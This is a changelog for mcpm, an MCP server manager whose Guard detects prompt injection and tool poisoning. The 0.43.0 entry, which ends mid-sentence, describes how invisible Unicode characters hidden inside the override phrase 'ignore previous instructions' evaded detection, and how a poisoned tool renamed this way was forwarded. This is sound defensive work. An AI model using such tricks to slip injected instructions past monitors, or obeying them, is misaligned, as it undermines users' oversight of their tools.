# Changelog

All notable changes to this project will be documented in this file.

## [Unreleased]

_Add entries here, never under a stamped version_ — a release commit renames this
heading, and a branch that wrote beneath it merges without conflict straight into a
published section (it happened to #170).

## [0.58.0] - 2027-01-02

### Added

- [`mcpm preview-vscode <project-root>`](docs/PROJECT-SCOPE.md#vs-code-reconciliation-preview)
  compares a stack with project `.vscode/mcp.json` and local ownership evidence
  offline. Use `--json` to distinguish changes from blocked comparisons in CI.

### Fixed

- Concurrent `mcpm guard enable --confine` commands keep both servers' profiles.
  When they enroll the same server, both use the saved profile's marker.

## [0.57.0] - 2026-12-30

### Added

- `mcpm guard status --client codex --coverage` reports [Guard configuration](docs/GUARD.md#codex-guard-coverage)
  for one Codex user file. It counts unknown and unsupported entries and
  leaves session loading and enforcement unknown.
- Bash completion offers compatible selectors for Codex Guard status.
- The [stateful Guard benchmark](docs/GUARD.md#benchmark-stateful-tool-changes)
  checks seven synthetic sequences, including restart with a saved pin
  and reset without one. Run it from a source checkout. Its results are
  separate from the 57-case stateless benchmark.

## [0.56.0] - 2026-12-29

### Fixed

- Guard detects [concealed access to sensitive files](docs/SIGNATURES.md#concealed-access-to-sensitive-files).
  By default, matching tool descriptions block even on the first listing.
  Matching retrieved prompts trigger a warning and are forwarded.

### Changed

- Refresh the README quick start and link to the [no-install Guard replay](https://getmcpm.github.io/guard-playground/replay/).
- Update the source lockfile to `@inquirer/prompts` 10.0.2 and the native
  and Linux validation fixtures to Node 26.15.1. The CLI's supported Node
  versions stay the same.

## [0.55.0] - 2026-12-27

### Added

- [Local tool-change demo](docs/GUARD.md#replay-tool-changes-locally) with
  an offline viewer for captured Guard warnings, blocks and a restart using
  a saved pin. Run it from a repository checkout.
- Preview, wrap, inspect and restore a single [Codex user stdio entry](docs/GUARD.md#codex-user-stdio)
  with explicit `--client codex --server <name>`. Check both launches against
  supported local policy at configuration time and again before starting the server.
  Guard cleanup retains pins for names in the selected Codex user file.

### Fixed

- Bind the Codex home to the wrapper hash and recheck Codex names under
  the pins lock. Cleanup prunes only reported names that remain orphaned.
- Keep executable paths and raw spawn errors out of Guard diagnostics and
  retained spawn-failure events.

### Dependencies

- Update `@inquirer/prompts` to the 10.x line. The source lockfile now
  resolves the MCP SDK to 1.32.3 and the MCP client and server to 2.6.0.

## [0.54.13] - 2026-12-22

### Security

- Require `@sigstore/verify` 4.1.5 or later in the 4.x line for stricter
  certificate and transparency log checks on npm provenance.

## [0.54.12] - 2026-12-19

**Before upgrading** — Check [stack and lock limits](docs/CONTRACTS.md) if
you use large manifests. Use regular files instead of symlinks. Each file can
contain at most 256 servers and must fit within 1 MiB. If you rely on an
external scanner, use the opt-in
[CLI audit report](docs/AUDIT-REPORT.md) and verify that the scanner works
with the restricted environment.

### Security

- Keep the read-only `mcpm_audit_report` tool on registry and built-in static
  evidence only. External scanner processes now receive an allowlisted operational
  environment instead of inheriting ambient credentials (#478).
- Bound stack and lock reads, schema cardinality and manifest-controlled
  registry, integrity, provenance and scanner concurrency. Oversized or
  over-limit project manifests now fail before external work begins.
  Validate generated locks and exports before writing. Export preflight
  reports when the combined stack exceeds the limits (#480).
- Serialize each client-config read-modify-write, reject concurrent file
  replacement before commit and use writer-owned staging paths. Guard
  replacements are re-read before enable or disable reports success (#481).
- Make multi-client `mcpm install` preflight every client policy and record
  tracking before client activation. If a failed install cannot confirm client
  recovery, keep tracking and leave encrypted secrets untouched for any
  remaining placeholders. Report skipped secret rollback in human and JSON output.
  Preserve rollback receipts if releasing the store lock fails. Report incomplete
  recovery in `--json` without including underlying error messages (#479).

## [0.54.11] - 2026-12-18

**Before upgrading:** Review VS Code Guard entries that use variables in
commands or arguments. If VS Code expands a variable, Guard can refuse the
launch even when the saved wrapper is recognized. Follow the
[recovery guidance](docs/GUARD.md#recovering-an-ambiguous-wrapper) and use
reviewed, non-secret literals before re-enabling. Keep the server stopped if
the launch requires dynamic values (#469, #474).

### Dependencies

- Update the MCP server and client packages together to the 2.5 line (#417).
- Update the Vite build and test override and the protocol fixture to 8.3.7
  (#472). Update semver to 7.8.6 in the native-client and protocol fixture
  locks (#476).

### Documentation

- Distinguish the audit threshold check from actual npm scores. Warn
  that an accepted threshold can select every npm server for removal.
- Explain why `audit --fix` can refuse a threshold when scanner coverage
  varies by server. Remove the misleading numeric retry suggestion and
  clarify that a configured scanner can run during `--report-json`.
- Explain when configured external scanners can run during assessment
  and stack previews. Clarify how MCP tools truncate registry explanations.
- Explain relay exit codes when a child terminates by signal and correct
  the historical v0.28.0 fixture counts.
- Document how a broken pipe can mask the relay child's exit in v0.54.10
  and why a rejected confinement store can abort enrollment with exit 0.
- Distinguish the `guard unmute` message in v0.54.10 from the new
  missing-override message and describe which fields `mcpm info` displays.
- Report when `guard unmute` finds no matching override. Clarify which MCP
  tools enforce trust floors, how SARIF links rules to OWASP categories
  and how to enable Guard confinement.
- Clarify when Guard can wrap a command and keep a URL in the same client
  entry, and why wrapper status cannot confirm which transport is in use.
- Clarify which Cursor settings survive forced installation and when
  stack export selects a URL over a command.
- Explain why a PyPI version can go unchecked in `mcpm diff` and identify
  `verify --json` entries in `unenforceable` as locked server names.
- Describe both Guard launcher forms and their startup requirements.
  Clarify confinement options and how the verification Action uses npx.
- Explain why a new lock can lack npm integrity baselines and when
  verification can report missing server declarations.
- Explain when a stack and lock conflict takes precedence over individual
  client URL checks in `mcpm diff`.
- Clarify when Guard warns about policy checksums and which drift
  comparisons can supply a replacement tool hash.
- Document the derived confinement scratch directory and the position
  of wrapper arguments relative to the original command.
- Clarify client detection before frozen checks and where to find server
  names behind the verification Action's package-level summary.
- Report the release age used by `mcpm_up` and clarify offline import,
  startup and server-name checks. The revised npm launcher and typosquatting
  messages change the corresponding message-based SARIF fingerprints.
- Explain how partial updates affect the shared store, which client supplies
  each import preview and scan, and which fields sync and Doctor compare.
  Count only new names in import confirmations.
- Clarify Gemini HTTP export limits, the client inventory used by
  `mcpm_audit`, and Guard guidance for missing commands, confinement
  output and integrity reset confirmation.
- Warn about Cursor URL settings lost during stack installation. Clarify
  file creation modes, audit inventory version limits and MCP input errors.
- Explain what stack export omits, when a failed command can still replace
  a lock or remove entries, and how npm snapshots and Guard files are stored.
- Clarify which client and version `diff` compares, when `up --strict`
  plans removals and when `sync --check` can succeed without a comparison.
  Link the Guard pin file to its schema.
- Distinguish tool pins from handshake pins in cleanup. Clarify audit
  exit codes, verification failures, mixed secret storage, build signer
  identity and the limits of checking retained tool names.
- Clarify offline Guard limits, pin previews, interactive JSON prompts,
  external scan scoring, per-entry secret storage, version ordering,
  lock naming and network use during publication.
- Show install assessment points without claiming publisher verification,
  clean tool definitions or an external scan pass. Clarify runtime lookup
  failures and the scope of the MCPTox fixture tests.
- Omit install suggestions for deleted listings and clarify trust scoring,
  release authentication and synthetic fixture counts.
- Correction to v0.35.0: U+051D is Cyrillic small letter we. The tool-name
  warning checks character classes and can flag accented Latin names
  such as `café` without any change of script.
- Clarify custom registry selection after a local preview, client scope
  for duplicate installs, Node support and per-leaf signature matches.
- Keep missing-manifest recovery in preview mode, explain the MCP install
  score floor and scope confinement setup to individual stdio entries.
- Explain which environment sources `mcpm_up` excludes, when the CLI skips
  URL entries and how to recover when `sync` detects no client configs.
- Scope strict removal and diff messages to the selected stack. Limit
  keychain setup advice to affected entries and distinguish empty,
  undetected and unreadable client configurations.
- Keep stack recovery instructions scoped to the original file and options.
  Explain which servers a profile selects, how to unwrap one client entry
  and how Guard findings map to MCP03.
- Clarify which Guard findings reach the event log, which sessions a mute
  affects, how to confirm a pin integrity reset and when `up --frozen`
  creates a missing lock file.
- Scope client recovery and URL installation guidance, document the discovery
  version array and distinguish Guard findings from live relay actions.
- Explain why existing URL entries remain configured when Guard skips them,
  how consent is shared by name and which sessions a signature mute affects.
- Clarify partial client writes, verification coverage, the minimum trust
  score for `mcpm_setup`, doctor report fields and the unused registry
  option in `publish check`.
- Explain why client-specific removal clears tracking across clients. Scope
  empty audit and update messages to the mcpm store and clarify VS Code
  JSONC support in guard cleanup advice.
- Clarify trust evidence, diagnostic and import guidance, publishing thresholds,
  stack policy defaults, installation order and large-input inspection limits.
- Align drift, lock coverage and policy guidance with current behavior.
  Clarify MCP stack previews, supported clients, registry authentication,
  update ordering and blocked notifications.
- Clarify child environment recovery, pin persistence, tool drift baselines,
  policy logging, mute scope and the limits of `mcpm up --dry-run`.
- Correct guard recovery messages, confinement and pause guidance, and
  frozen verification diagnostics. The verification Action no longer calls
  a stack empty when its servers lack an integrity check.
- Correct install health and cancellation guidance, empty-store audit output,
  guard confirmation and cleanup messages, shell client suggestions, update
  version limits and backup documentation.
- Clarify frozen lock creation, verification coverage in published versions,
  guard policy edits, MCP workspace restrictions and versioned JSON outputs.
  List all supported clients in `mcpm guard enable` and `disable` help.

### Security

- Make `mcpm update` fail closed before carrying environment values or remote
  headers to a changed package identity or URL origin. Same-package version
  updates and same-origin URL path changes continue to preserve user settings.
- Reject non-portable registry environment variable names, encode new Guard
  declared-environment allowlists as structured arrays and refuse child startup
  when reconstructed wrapper material does not match its original-entry hash.
- Refuse symlinked, non-regular, replaced or oversized working-directory
  `.env` inputs before `mcpm up` resolves and persists declared server values.
- Prevent MCP `mcpm_list` from returning URL credentials, query/fragment data,
  command paths or argument values. Its inventory keeps server/client identity,
  a secret-safe endpoint or executable basename, transport and argument count.
- Harden `mcpm up`, `mcpm lock`, `mcpm guard enable`/`disable`, and MCP `mcpm_up` with verified regular-file reads for snapshots and MCP lockfiles, and private staging files for atomic writes. `mcpm up` publishes its first complete `.bak` snapshot without replacing an existing backup and stops before client writes when snapshot I/O fails. Guard recovery snapshots preserve the original bytes. MCP `mcpm_up` binds stack and lockfile access to a verified directory and uses the same parsed stack for auto-lock. MCP `mcpm_up` refuses symlinked workspace path components and reports an error on Windows, where this directory binding is unavailable.

### Fixed

- Refuse new or rebuilt VS Code Guard wrappers with known launch variables
  in the command or arguments. Explain how to recover existing wrappers when
  host substitution changes the exact launch hash.
- Report failed registry lookups as unassessed in audit summaries and set
  `healthCheckRun` to false on those legacy JSON rows. Warn that `--fix`
  can remove duplicate store records by name and mask lookup failures in
  the exit status. Removal and exit behavior are unchanged.
- Check only recorded lock entries when calculating `mcpm verify` coverage.
- Keep `mcpm update` and `mcpm outdated` from offering older or equivalent SemVer publications. Skip names with duplicate installation records and deleted or mismatched listings. Avoid claiming all servers are current when a check fails.
- Preserve concurrent `mcpm guard mute`, `unmute`, and `pause` edits by locking the policy read and write together.
- Preserve final inspected stdio replies when a guarded MCP server exits, including its first tool list. Allow up to two seconds after child exit for inspection and delivery. If the reader disconnects before or after child exit, finish pin commits already underway and return the child's exit code. Report failure if disconnect cleanup ends the child by signal.

## [0.54.10] - 2026-12-10

### Documentation

- Reconcile `README.md`, `docs/README.md`, `docs/USAGE.md`, `docs/MAINTAINER-WORKFLOW.md`, `docs/BACKLOG.md`, `docs/SECURITY-HARDENING.md`, and `docs/owasp-mcp-mapping.md` with shipped CLI commands, guard signatures, and `v0.54.9` release state (#407).

## [0.54.9] - 2026-12-09

### Security

- Sanitize config-supplied and registry-supplied strings with `sanitizeForTerminal` across human terminal output in `diff`, `update`, and `why` while keeping `--json` byte-faithful (#405).

### Changed

- Drop Node.js 22 support (`engines.node` is now `^24.15.0 || >=26.0.0`, CI and release dogfood matrices run Node 24 and 26, and the `@types/node` floor pin moves to `^24.19.4`) (#404).
- Verify source release invariants (`0.15.0` placeholder and `pnpm.overrides`) in CI and tests and trim duplicated architecture documentation (#402).

## [0.54.8] - 2026-12-07

### Security

- Sanitize config-supplied and registry-supplied strings with `sanitizeForTerminal` across human terminal output in `list`, `import`, `audit`, `search`, `info`, and `outdated` while keeping `--json` and `--sarif` byte-faithful (#401).

### Changed

- Update `@types/node`, `vitest`, and `@vitest/coverage-v8` in the development lockfile (#400).
- Update `actions/setup-node` to 7.2.0 in GitHub Actions workflows (#399).
- Record the v0.54.7 release and companion verification (#398).

## [0.54.7] - 2026-12-03

### Security

- Refresh the frozen source lock to Hono 4.13.23 and `@hono/node-server` 2.1.11 (#391).
- Update `ws` to 8.23.1 in the protocol validation harness (#394).

### Changed

- Pass VS Code validation fixture values as structured CDP arguments and bind the fixture to its final npm lock (#395, #396).
- Record the v0.54.6 release and companion verification (#393).

## [0.54.6] - 2026-12-01

### Security

- Update the CLI build and validation lockfiles to `cross-spawn` 7.1.2 for [GHSA-ghv9-86vm-4v8m](https://github.com/advisories/GHSA-ghv9-86vm-4v8m), a Windows batch-file command injection vulnerability in earlier versions.

### Added
- Add read-only `mcpm export --preflight` JSON reporting for client coverage and conflicting server definitions.
- Report fixed Codex project and user MCP declarations with `mcpm scope --client codex`.

### Changed

- Update Vitest, its V8 coverage provider, and fast-check in the development lockfile.
- Update the SBOM action and Scorecard's SARIF uploader in GitHub Actions.

## [0.54.5] - 2026-11-25

### Fixed

- Describe the starter `mcpm.yaml` scaffold in zsh and fish completions for `mcpm init`.

### Changed

- Update runtime dependencies to Commander 15.1.0, Inquirer Prompts 8.8.0, and Ora 10.0.0. The supported Node.js range is unchanged.
- Refresh the native-client and protocol validation locks to Hono 4.13.18 and `@hono/node-server` 2.1.11 (native client) and 2.1.8 (protocol sandbox).
- Record the verification evidence for v0.54.3 and v0.54.4.

## [0.54.4] - 2026-11-20

### Fixed

- Report unreadable client configs in `sync`, `list` and `diff` without treating them as absent.

## [0.54.3] - 2026-11-20

### Fixed

- Compare remote endpoint and transport drift per client in `mcpm diff` without printing endpoint values.

## [0.54.2] - 2026-11-20

### Fixed

- Restore readable Git diffs for frozen integrity verification without changing cache keys.

## [0.54.1] - 2026-11-20

### Fixed

- Return an empty JSON array from `mcpm update --json` and `mcpm outdated --json` when no servers are installed.

## [0.54.0] - 2026-11-13

### Added

- Add separate strict zero-argument `mcpm_audit_report` MCP tool, reusing the version-1 CLI store coverage report with advertised output schema, structured content and equivalent JSON text in modern/legacy protocols. Preserve existing `mcpm_audit`, scoring and opt-in scanner behavior.

## [0.53.0] - 2026-11-11

### Added

- Add CLI-only `mcpm audit --report-json` version-1 coverage evidence for the fixed mcpm store and latest registry metadata: explicit inventory gaps, per-item registry/static/external/health states and separate empty/no-findings/incomplete outcomes. Preserve legacy audit JSON, SARIF, MCP and score/gate behavior; no report-mode writes or expanded client discovery.

### Documentation

- Clarify homepage discovery versus trust assessment, show server installation and explicit guard activation, and qualify account/subscription copy.

- Add a standalone dark project homepage under `website/`, with a command preview, client adapter overview, installation and explicit security boundaries; add Netlify staging configuration for GitHub deployments.

- Shorten onboarding, index task guides, correct trust/guard/verification and historical-status claims, and compare stdio runtime inspection, server confinement and agent lifecycle hooks without changing behavior.

## [0.52.1] - 2026-11-10

### Changed

- Publish an email-metadata patch using the verified npm maintainer contact `hello@m1ngshum.com`; runtime code and dependencies are unchanged from 0.52.0. Historical npm versions retain their original metadata.
- Keep guard-playground and mcp-guardbench pinned to their tested 0.52.0 baseline for this metadata-only patch; no companion merge or deployment is included.

## [0.52.0] - 2026-11-08

### Added

- Extend read-only `mcpm scope` with explicit `--client vscode`: fixed VS Code/Copilot configuration origins, format-specific JSON/JSONC reads, duplicate-declaration metadata and instruction-file metadata. Selected profile, forwarding, loading and enforcement remain unknown; Claude Code stays the default.

## [0.51.0] - 2026-11-06

### Added

- Experimental `mcpm review-artifacts` compares two explicit local USTAR skill/plugin snapshots without extraction or execution. Receipts bind file hashes, mode changes, declarations and literal references to retained bytes, with separate byte/declaration coverage and unknown host state.

## [0.50.1] - 2026-11-06

### Fixed

- Keep Claude Code policy checks usable for projects beneath home by recognizing the existing user settings source once. Restore explicit initialization of empty current client configs while retaining strict policy-file parsing and exact original-byte backups.

- Preflight Claude Code stdio file-policy decisions before wrapping or rewriting launches, including original and wrapper argv; refuse local denial or unknown policy without weakening managed controls, and surface unobserved host-policy planes. Guard policy refusals return exit 1, including dry-run; existing wrappers are audited and exact teardown can restore native denial. Previews no longer create the consent/confinement store directory merely to read absent state.

### Documentation

- Share current contributor instructions through AGENTS.md, with a thin Claude import and repo-owned development/release skills; retain the former context file in a dated historical archive.
- Clarify in the public mcpm skill (1.2.1) that native inspection commands such as Claude Code `mcp get` can execute a server; add authored scope/wrapper/doctor acceptance scenarios without claiming model compliance.

## [0.50.0] - 2026-11-06

### Added

- Read-only `mcpm scope <project-root> [--json]` for bounded Claude Code MCP declarations and instruction-file metadata, with possible scope shadowing and explicit unreadable/unsupported coverage; effective loading and enforcement remain unknown.

### Changed

- Refresh CLI dependencies and migrate build/test tooling to tsup 9 and Vite 8, preserving all nine dependency overrides and the supported Node floors.
- Refresh the isolated protocol fixture to Inspector 2.11.0 and patched transitive dependencies; keep the published CLI 0.47.0 and SDK reference versions pinned.



## [0.49.2] - 2026-11-05

### Fixed

- Recognize guard wrappers by launcher and valid marker rather than server-owned arguments; refuse ambiguous legacy or malformed wrappers with recovery guidance.

## [0.49.1] - 2026-11-05

### Added

- Separate native `mcpm_doctor` validation suite for VS Code and Claude Code:
  real serve discovery/calls, direct and guarded results, malformed/denied config
  evidence and recovery, with native-visible and MCP-wire assertions.

### Fixed

- Reject malformed client configuration containers before reads or writes.
- Refuse false-success MCP removals and propagate non-absence store failures.
- Validate external scanner output before scoring and compare full SRI digest sets.
- Preserve unreadable/malformed prior locks; report skipped import/export clients.

## [0.49.0] - 2026-11-03

Publication verified on npm and the official MCP Registry. The published archive
matched npm integrity and passed 87 SDK sandbox checks with zero failures.
See [doctor validation](docs/DOCTOR-EVIDENCE-VALIDATION.md#published-v0490).

### Added

- `mcpm_doctor` now advertises its existing schemaVersion1 health model via an
  output schema and structuredContent alongside unchanged JSON text. Read errors,
  skipped entries, nullable advisory comparison and secret-finding metadata stay visible.
- Packed-candidate doctor evidence cases cover legacy, auto and pinned-modern SDK
  clients with synthetic missing/malformed/skipped/denied configs and recovery.

### Fixed

- Doctor config-existence checks no longer report permission or I/O failures as
  missing files and clean health; non-ENOENT/ENOTDIR errors propagate in MCP and CLI.

## [0.48.1] - 2026-10-31

PATCH: close Skills and resource discovery metadata inspection gaps.
Publication verified: npm/MCP latest0.48.1; exact archive integrity and authenticated
source/workflow provenance, signed SBOM/tamper rejection and clean install pass.
Exact published archive:75 protocol passes, zero failures, two expected unsupported
reference combinations and four exclusions. [Publish workflow](https://github.com/getmcpm/cli/actions/runs/41099484146).

### Added

- Guard inspection of Skills frontmatter and resource discovery metadata, including
  directory listings, using existing injection and concealment checks. Critical
  metadata matches block; skill resource text retains warn-and-forward semantics.
- Offline real-SDK Skills fixtures compare benign and poisoned discovery/get/read
  paths over modern and legacy stdio, separately from the pinned reference matrix.

## [0.48.0] - 2026-10-30

MINOR: modern MCP serve with legacy stdio compatibility.
Publication verified: npm/MCP registry latest 0.48.0; actual tarball integrity,
authenticated source/workflow provenance, signed SBOM/tamper rejection and clean
install pass. Exact published archive: 43 protocol passes, zero failures, two
expected unsupported reference-peer combinations. [Publish workflow](https://github.com/getmcpm/cli/actions/runs/41021055043).

### Added

- Explicit modern and legacy stdio support for `mcpm serve` through the official
  v2 server SDK, preserving all nine tools, strict input schemas and trust gates.
- Separately identified packed-candidate protocol sandbox checks alongside the
  unchanged published baseline, including real modern/legacy calls, version
  rejection, strict validation and the existing guard attack/recovery matrix.

## [0.47.8] - 2026-10-30

PATCH: effective Gemini user-global disable.
Publication verified: npm/official registry latest 0.47.8; actual tarball
integrity/provenance, signed SBOM/tamper rejection and clean-install dogfood pass.
[Publish run](https://github.com/getmcpm/cli/actions/runs/41003684259).

### Fixed

- Gemini global disable now parks definitions outside active `mcpServers`, sharing
  Cursor's adapter behavior. Rerun disable to repair older ignored `disabled:true`
  flags. Force install, update and guard replacement preserve parked state;
  explicit enable restores it. Native exclusions and enablement state stay intact.
- Extend the real offline Gemini lifecycle harness with zero-target-traffic and
  fresh active-control checks while disabled, including guarded update, force
  install and parked removal. Native toggle incompatibility remains separate.

## [0.47.7] - 2026-10-26

PATCH: effective Cursor global disable and bounded Gemini CLI validation.
Publication verified: npm/official registry latest 0.47.7; actual tarball
integrity/provenance, signed SBOM/tamper rejection and clean-install dogfood pass.
[Publish run](https://github.com/getmcpm/cli/actions/runs/40362946189).

### Fixed

- Cursor disable parks the global definition outside `mcpServers` and restores
  it on enable. Force replacement, guard changes and removal retain disabled
  state; rerunning disable repairs old flags. No approval state is changed.

### Added

- Bounded real Gemini CLI lifecycle/connection validation with synthetic state,
  untrusted-folder refusal, explicit fixture trust and native toggle controls.
  Its ignored mcpm disabled flag is an explicit limitation, not a pass.
- Native peer negotiation checks for `2025-06-18` and `2025-11-25`.

## [0.47.5] - 2026-10-23

PATCH: native workspace/server trust validation tooling and documentation.
Application source and dependencies are unchanged from v0.47.4.

### Added

- Separate candidate-only native workspace/server trust validation for pinned
  VS Code 1.141.0 and Claude Code 2.1.296 in disposable macOS VMs. Four cases
  per client cover workspace refusal, server refusal, restart persistence and
  changed definitions with exact UI decisions and peer traffic. VS Code's
  nonce trust is exercised through its explicitly enabled `cursor-workspace`
  import path; native `.vscode/mcp.json` remains governed by Workspace Trust.
  Claude Code persists the approved project server name and does not re-prompt
  when that definition changes. Production code, dependencies and fixed
  published baselines are unchanged.

## [0.47.4] - 2026-10-18

PATCH maintenance release: dependency and build-workflow updates. Application
source, CLI commands, guard signatures and supported protocol claims are unchanged.

### Changed

- Locked `zod` 4.6.5 → 4.6.7 and `vitest` / `@vitest/coverage-v8` 5.0.3 → 5.0.5,
  with the `pnpm.overrides` block preserved. Dependabot's #264 and #265 drop that
  block and fail `pnpm install --frozen-lockfile` (`ERR_PNPM_LOCKFILE_CONFIG_MISMATCH`);
  same #204/#244 precedent. `package.json` ranges are unchanged.
- Includes the previously merged MCP SDK 1.31.0 → 1.32.1, Inquirer prompts
  8.7.2 → 8.7.3 and Node typings 22.20.4 → 22.20.5 updates. Security overrides
  and the isolated protocol/native test baselines remain unchanged.
- Refresh pinned SBOM, Node setup, artifact upload and Scorecard GitHub Actions.

### Validation

- Fresh Astra review of #267 found no actionable issues. Independent frozen
  installs, typecheck/build, all 3,588 source tests, coverage thresholds and
  22 native harness self-checks pass. Packed-artifact install smoke and real
  stdio tool discovery, valid calls and invalid-argument rejection also pass.
- These checks do not add fresh native VM, live provider/model or universal
  protocol-conformance evidence.

## [0.47.3] - 2026-10-13

PATCH by content: fixes VS Code JSONC configuration preservation and adds
native-client validation tooling. No new CLI command, signature or protocol
claim. Tagged during the 2026-09-15 → 10-15 release freeze on the maintainer's
explicit "merge #261, release" instruction.

### Fixed

- VS Code user-global `mcp.json` accepts comments and trailing commas. Install,
  guard, update, toggle and remove edit only the selected server, preserving
  unrelated configuration/comments and the original raw backup. Invalid JSONC
  and ambiguous duplicate server paths refuse before writes. Other clients keep
  strict JSON parsing; managed configuration locations are unchanged.

### Added

- Separate native default-consent validation for VS Code and Claude Code:
  one-shot approval, denial/Escape before dispatch, exact-tool persistence and
  guard blocking after client approval. Uses actual native UI with synthetic
  tools/model responses in disposable macOS VMs. Reviewed measurements pass
  four cases per client. VS Code uses custom in-app dialogs; live providers,
  native macOS dialogs, workspace/server trust and inline chat/Agent Host
  remain outside its scope.
- Explicit candidate-artifact native validation, with archive integrity and
  complete executable file-set hashes, plus realistic JSONC/input/environment-variable fixtures.
  The default published baseline remains 0.47.1; live model and normal approval
  behavior remain outside these tests.

## [0.47.2] - 2026-10-12

PATCH by content: native-client test tooling and documentation only; production
source and dependencies are unchanged. Tagged during the 2026-09-15 → 10-15
release freeze on the maintainer's explicit "merge #257, release" instruction.

### Added

- Native VS Code/Claude Code smoke tooling with pinned public inputs, fresh
  macOS VM clones, actual global adapter lifecycle/tool calls, scoped fixture
  consent, deterministic model inputs and bounded evidence. Account-free
  self-checks run in CI; live providers/chat behavior and other platforms remain
  outside the measured scope. Production dependencies/runtime are unchanged.

## [0.47.1] - 2026-10-10

PATCH by content: test tooling and documentation only; production source and
dependencies are unchanged. Tagged during the 2026-09-15 → 10-15 release freeze
on the maintainer's explicit "merge #248, release" instruction.

### Added

- Reproducible offline container validation of the pinned published CLI against
  SDK v1/v2 peers and Inspector, with direct/guarded comparisons, bounded
  synthetic evidence and explicit unsupported/not-tested results. CI preserves
  the compatibility report. This adds test tooling, not runtime behavior or an
  installed-client/full-conformance guarantee.

## [0.47.0] - 2026-10-09

MINOR by content: new modern MCP carrier coverage and an additive diagnostic
change published guard verdicts. Tagged during the 2026-09-15 → 10-15 release
freeze on the maintainer's explicit "merge, release" instruction. No SDK upgrade,
HTTP relay, or complete protocol-conformance claim.

### Fixed

- Guard inspection now reaches MCP 2026-07-28 discovery instructions, reserved
  server identity metadata, and sampling/elicitation embedded in `inputRequests`.
  Discovery capabilities/identity reuse existing declaration pins and drift
  warnings. Sampling tool definitions use existing metadata detectors in both
  legacy requests and modern results. A blocked embedded request replaces the
  enclosing response with a client-directed error preserving its id.
- Unknown or malformed embedded input requests emit
  `guard-unsupported-input-request` as a coverage warning in offline inspection
  and the relay. Opaque `requestState` is forwarded untouched. This is bounded
  stdio carrier coverage, not full modern-protocol conformance or HTTP protection.

## [0.46.0] - 2026-10-08

MINOR by content: versioned agent evidence contracts and a portable usage skill,
plus actual package-version binding for generated launches. Tagged during the
2026-09-15 → 10-15 release freeze on the maintainer's explicit "merge, and tag
release" instruction.

### Changed

- Give `mcpm_search` and `mcpm_info` versioned output schemas and structured
  results alongside their existing JSON text. Preserve existing score fields;
  add registry lifecycle status, findings, score context and checks not run.
  Document the existing `verify --json` version-1 contract without changing its
  gate behavior. Add a portable mcpm workflow skill and evaluation scenarios;
  cross-client behavioral and performance evaluation remains pending.
- Refresh runtime dependencies to MCP SDK 1.31.0 and Chalk 6.0.1 while retaining
  all security override constraints.

### Fixed

- Package launches now include the actual npm/PyPI version or explicit OCI tag/digest;
  MCP publication versions are never substituted for missing package versions.
  PyPI uses strict equality to exclude unlocked local-version suffixes.
  New locks record `packageVersion`. `up` checks the locked publication and package
  tuple for every client before backups, secrets or config writes, including dry-run,
  and keeps Cursor on a locked package instead of switching to HTTP. Conflicting
  package/integrity/provenance versions refuse; old locks without package evidence
  require re-locking. Existing generated launches migrate while retaining guard,
  confinement, custom arguments, disabled state, credentials and native settings.
  Explicit OCI tags remain mutable, and package-manager downloads remain independent
  of mcpm's published-record integrity checks.
- Patch transitive `proxy-addr` and `source-map-js` security advisories with
  versions 2.0.8 and 1.2.2 respectively.

## [0.45.0] - 2026-10-06

MINOR by content: updates now refuse registry-deleted servers and unsafe or
ambiguous client configurations; guard enable and guarded updates refuse external
`envFile` settings so they cannot configure the guard before startup isolation.
Tagged during the 2026-09-15 → 10-15 release freeze on the maintainer's explicit
"merge, and tag" instruction.

### Fixed

- `mcpm update` now keeps guard and confinement wrapping, disabled state,
  credentials, appended user arguments and native client settings. Registry
  launch arguments are refreshed against the installed version; ambiguous custom
  launches, unreadable or missing configs, and malformed guard markers are left
  untouched with a warning. Malformed-env recovery also keeps valid launch args,
  disabled state and native settings. When no client is updated the stored version stays
  unchanged; partial updates still name the clients left behind. Registry-deleted
  servers are refused before confirmation or any config/store write.
- Guard enable/disable now preserve per-server client fields, including `cwd`,
  `timeout`, Gemini's `includeTools`, and VS Code's `type`. External `envFile`
  settings are preserved on unguarded updates and guard disable; guard enable
  and guarded updates refuse them with instructions to move settings into `env`,
  because the client loads the file into the guard before it can isolate startup
  controls. No config is rewritten on that refusal.

## [0.44.0] - 2026-10-05

MINOR by content: registry startup/control declarations now produce a high tier-1
advisory that can lower trust scores, and confined macOS launches refuse declared
`DYLD_*` settings. Tagged during the 2026-09-15 → 10-15 release freeze on the
maintainer's explicit "tag release" instruction (the eleventh override).

### Fixed

- Server-declared Node startup and loader settings (including `NODE_OPTIONS --import/--require`)
  no longer configure the IDE-launched guard before its inspection or confinement
  code runs. They, declared `MCPM_*` controls, and home/path overrides are transported privately,
  validated, and restored only into the server child env; keychain placeholders
  remain unresolved references until child-only resolution. The transport is plaintext
  JSON, not encryption. Disable reconstructs the original environment while
  retaining the hash's original key list. Malformed transport refuses child startup.
  Existing wraps must be disabled and enabled again; upgrading alone cannot fix
  startup env already attached to the guard. Ambient IDE/shell loaders remain outside
  this protection; the guard retains ambient home/path settings. Confined macOS launches refuse
  declared `DYLD_*` settings because `sandbox-exec` strips them. Registry metadata
  declaring loader/control settings now emits a high tier-1 `install-script`
  advisory without exposing the value (#117).

### Changed

- `fast-uri` transitive override bumped `^3.1.6` → `^3.1.8`, closing Dependabot alert
  #61 (GHSA-hrr3-gc8f-f4qj, medium: inconsistent host case normalization via
  percent-encoded octets; fixed in 3.1.8). Pulled in via `@modelcontextprotocol/sdk` →
  `ajv` / `ajv-formats`; `pnpm why fast-uri` resolves a single copy, 3.1.8.

## [0.43.0] - 2026-09-30

### Fixed

- **The guard's three "renders as nothing" lists each missed about 4,020 of Unicode's
  4,174 invisible codepoints, so `ig<U+034F>nore previous instructions` scored zero
  findings on block-capable carriers where the ZWSP spelling blocks, and a poisoned tool
  renamed with an invisible character was forwarded as a new tool.** `PATTERN_BREAKERS`
  (what the match pipeline strips), `HIDDEN_CHAR_CLASS` (the metadata presence
  detector) and `INVISIBLE_CHARS` (tool names) each named the same six families and
  missed 4,018, 4,025 and 4,023 of the 4,174 `Default_Ignorable_Code_Point` codepoints
  (Node 24.20.0, Unicode 17.0): the combining grapheme joiner U+034F, the Arabic letter
  mark U+061C, the Hangul fillers, Khmer U+17B4–17B5, the Mongolian format
  characters U+180B–180F, every variation selector, U+FFF0–FFF8, the Duployan and
  musical-symbol format controls U+1BCA0–1BCA3 and U+1D173–1D17A, and the tag block above
  U+E007F.
  Measured through the v0.42.5 binary: U+034F inside `ignore` on `tools/list`,
  `tool_response` and `initialize.instructions`, and inside `seed` on
